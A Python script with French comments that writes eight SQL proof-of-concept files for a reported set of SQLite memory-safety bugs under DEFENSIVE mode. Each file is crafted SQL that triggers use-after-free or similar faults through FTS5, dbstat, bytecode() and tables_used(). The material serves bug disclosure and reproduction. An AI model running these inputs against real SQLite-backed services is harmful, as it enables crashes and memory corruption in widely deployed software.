#!/usr/bin/env python3
"""mk_pocs.py <outdir> - genere les 7 PoC SQL du second rapport SQLite du 01/12/2026
(« Six memory-safety issues under DEFENSIVE=ON », Dominik Maier,
https://sqlite.org/bugs/info/2026-12-01T11:02:31Z), tels que donnes dans le forum.

Fichiers : issue1.sql, issue2a.sql, issue2b.sql, issue3.sql, issue4.sql,
           issue5a.sql, issue5b.sql, issue6.sql
"""
import os
import sys

ISSUE1 = """.bail off
.dbconfig defensive on
.dbconfig trusted_schema off
CREATE VIRTUAL TABLE ft USING fts5(c0, c1);
INSERT INTO ft(rowid, c0, c1) VALUES(1, 'hello', 'world'), (2, 'hello', 'world');
INSERT INTO ft(ft, rank) VALUES('rank', 'bm25(1.0, 2.0)');
CREATE TABLE t_parent(id INT PRIMARY KEY, val REAL);
INSERT INTO t_parent VALUES(1, 0.0), (2, 0.0);
CREATE TRIGGER tr_upd AFTER UPDATE ON t_parent BEGIN
 INSERT INTO ft(ft, rank) VALUES('rank', 'bm25(10.0, 20.0)');
END;
INSERT INTO t_parent(id, val)
SELECT ft.rowid, CASE WHEN ft.rowid=1 THEN 1.0 ELSE ft.rank END
FROM ft
WHERE ft MATCH 'hello'
ON CONFLICT(id) DO UPDATE SET val = excluded.val;
"""

ISSUE2A = """.bail off
.dbconfig defensive on
PRAGMA trusted_schema=ON;
CREATE TABLE t_src(id INTEGER PRIMARY KEY, a TEXT);
INSERT INTO t_src VALUES(1, 'hello'), (2, 'world');
CREATE VIRTUAL TABLE ft USING fts5(a, content='t_src', content_rowid='id');
INSERT INTO ft(rowid, a) VALUES(1, 'hello'), (2, 'world');
DELETE FROM ft WHERE rowid = 999;
CREATE VIEW blob_rowid AS SELECT 1 AS rowid, 1 AS nodeno;
CREATE VIEW blob_parent AS SELECT 1 AS nodeno, 1 AS parentnode WHERE 0;
CREATE VIEW blob_node AS
 SELECT 1 AS nodeno, substr(X'0000000100000000000000010000000000000000',
1, 20 + length(b.a)*0) AS data
 FROM ft b WHERE b.rowid = 2;
CREATE VIEW blob AS SELECT 1 AS id, 0.0 AS x1, 0.0 AS x2;
CREATE VIEW text_rowid AS SELECT 1 AS rowid, 1 AS nodeno;
CREATE VIEW text_parent AS SELECT 1 AS nodeno, 1 AS parentnode WHERE 0;
CREATE VIEW text_node AS
 SELECT 1 AS nodeno, substr(X'0000000100000000000000010000000000000000',
1, 20 + length(rtreecheck(typeof(zeroblob(length(a.a)))))*0) AS data
 FROM ft a WHERE a.rowid = 2;
CREATE VIEW text AS SELECT 1 AS id, 0.0 AS x1, 0.0 AS x2;
CREATE TABLE t_rows(id INT, v ANY);
INSERT INTO t_rows VALUES(1, 'a'), (2, 1);
DROP TABLE t_src;
CREATE VIEW t_src AS
 SELECT id, CASE WHEN id = 1 THEN rtreecheck(typeof(v)) ELSE 'world' END
AS a
 FROM t_rows;
DELETE FROM ft WHERE ft MATCH 'hello';
"""

ISSUE2B = """.bail off
.dbconfig defensive on
.dbconfig trusted_schema off
CREATE TABLE t_src(id INTEGER PRIMARY KEY, a TEXT);
INSERT INTO t_src VALUES(1, 'hello'), (2, 'world');
CREATE VIRTUAL TABLE ft USING fts5(a, content='t_src', content_rowid='id');
INSERT INTO ft(rowid, a) VALUES(1, 'hello'), (2, 'world');
DELETE FROM ft WHERE rowid = 999;
CREATE TABLE t_rows(id INT);
INSERT INTO t_rows VALUES(1), (2);
DROP TABLE t_src;
CREATE VIEW t_src AS
 SELECT id,
 CASE WHEN id = 1 THEN
 (SELECT a.a || (SELECT b.a FROM ft b WHERE b.rowid = 2)
 FROM ft a WHERE a.rowid = 2)
 ELSE 'world' END AS a
 FROM t_rows;
DELETE FROM ft WHERE ft MATCH 'hello';
"""


def issue3():
    name = "s_" + "a" * 1500
    return """.bail off
.dbconfig defensive on
.dbconfig trusted_schema off
ATTACH ':memory:' AS aux1;
ATTACH ':memory:' AS aux2;
ATTACH ':memory:' AS %s;
CREATE VIRTUAL TABLE temp.d_aux3 USING dbstat(%s);
DETACH aux2;
DETACH %s;
SELECT * FROM temp.d_aux3;
""" % (name, name, name)


ISSUE4 = """.bail off
.dbconfig defensive on
.dbconfig trusted_schema off
SELECT DISTINCT p4 FROM (
 SELECT p4, count(*) FROM bytecode('SELECT * FROM sqlite_schema') WHERE opcode = 'OpenRead'
);
"""

ISSUE5A = """.bail off
.dbconfig defensive on
.dbconfig trusted_schema off
CREATE TABLE t_target_table_name_for_uaf(a INT);
SELECT
 type,
 (SELECT count(*) FROM bytecode('PRAGMA writable_schema=RESET')),
 name
FROM tables_used('SELECT * FROM t_target_table_name_for_uaf');
"""

ISSUE5B = """.bail off
.dbconfig defensive on
.dbconfig trusted_schema off
CREATE TABLE t_strict_target_for_p4_uaf(a INT) STRICT;
SELECT
 opcode,
 (SELECT count(*) FROM bytecode('PRAGMA writable_schema=RESET')),
 p4
FROM bytecode('INSERT INTO t_strict_target_for_p4_uaf VALUES(1)')
WHERE opcode = 'TypeCheck';
"""

ISSUE6 = """.dbconfig defensive on
.dbconfig trusted_schema off
CREATE VIRTUAL TABLE td1 USING fts5(a, b, tokendata=1, detail=none, prefix='2', u_meta UNINDEXED, locale=1);
INSERT INTO td1(rowid,a,u_meta) VALUES(91,fts5_locale('en_US','dependent element historic controllable controlling rollinstall waterfall'),'m0');
INSERT INTO td1(td1, rank) VALUES('pgsz', 32), ('secure-delete', 1), ('crisismerge', 2);
INSERT INTO td1(td1, rank) VALUES('hashsize', 128),('usermerge', 4),('deletemerge', 10),('secure-delete', 1),('insttoken', 1),('automerge', 0);
INSERT INTO td1(rowid, a, b) VALUES(512, 'alpha beta', 'gamma'), (1, 'alpha delta', 'epsilon'), (3, 'alpha zeta', 'eta');
INSERT INTO td1(a) VALUES('00_dup aa bb');
INSERT INTO td1(a) VALUES('00_dup bb cc');
INSERT INTO td1(a) VALUES('00_dup cc dd');
CREATE VIRTUAL TABLE IF NOT EXISTS temp.vc_m_2 USING fts5vocab('main','td1','col');
CREATE TEMP TABLE IF NOT EXISTS sk_m_2(t TEXT);
CREATE TEMP TRIGGER IF NOT EXISTS tr_sk_m_2 AFTER INSERT ON sk_m_2 BEGIN
INSERT INTO td1(a) VALUES('00_mut zz');
END;
INSERT OR IGNORE INTO sk_m_2 SELECT term FROM temp.vc_m_2 LIMIT 4;
"""

POCS = {
    "issue1.sql": ISSUE1,
    "issue2a.sql": ISSUE2A,
    "issue2b.sql": ISSUE2B,
    "issue3.sql": issue3(),
    "issue4.sql": ISSUE4,
    "issue5a.sql": ISSUE5A,
    "issue5b.sql": ISSUE5B,
    "issue6.sql": ISSUE6,
}


def main():
    out = sys.argv[1] if len(sys.argv) > 1 else "pocs"
    os.makedirs(out, exist_ok=True)
    for name, sql in POCS.items():
        with open(os.path.join(out, name), "w", encoding="utf-8") as f:
            f.write(sql)
    print("pocs:", " ".join(POCS))


if __name__ == "__main__":
    main()
